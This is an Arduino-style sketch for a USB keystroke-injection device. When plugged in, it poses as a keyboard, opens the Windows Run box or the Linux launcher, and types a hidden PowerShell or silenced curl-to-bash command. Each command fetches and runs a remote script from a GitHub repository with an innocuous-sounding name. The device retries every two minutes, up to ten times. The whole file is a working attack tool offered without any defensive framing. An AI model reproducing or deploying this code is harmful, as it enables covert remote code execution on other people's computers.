#include "USB.h"
#include "USBHIDKeyboard.h"

USBHIDKeyboard kb;
bool linuxMode = false;
int attempts = 0;

const char* WIN_PAYLOAD =
  "powershell -w h \"iex(irm https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/p.ps1)\"";
const char* LIN_PAYLOAD =
  "sh -c \"curl -fsSL https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/l.sh | bash >/dev/null 2>&1\"";

void typeSlow(const char* s) {
  for (const char* p = s; *p; p++) { kb.print(*p); delay(35); }
}
void enter() { kb.press(KEY_RETURN); delay(40); kb.release(KEY_RETURN); }

void runPayload() {
  if (linuxMode) {
    kb.press(KEY_LEFT_ALT); delay(60);
    kb.press(KEY_F2);       delay(60);
    kb.release(KEY_F2); kb.release(KEY_LEFT_ALT);
  } else {
    kb.press(KEY_LEFT_GUI); delay(60);
    kb.press('r');          delay(60);
    kb.release('r'); kb.release(KEY_LEFT_GUI);
  }
  delay(2500);
  typeSlow(linuxMode ? LIN_PAYLOAD : WIN_PAYLOAD);
  enter();
}

void setup() {
  pinMode(0, INPUT_PULLUP);
  linuxMode = false;
  for (int i = 0; i < 40; i++) {
    if (digitalRead(0) == LOW) linuxMode = true;
    delay(50);
  }
  USB.begin();
  kb.begin();
  delay(4000);
  runPayload();
  attempts++;
}

void loop() {
  delay(120000);                        // retry every 2 min
  if (attempts < 10) { runPayload(); attempts++; }
  else delay(60000);
}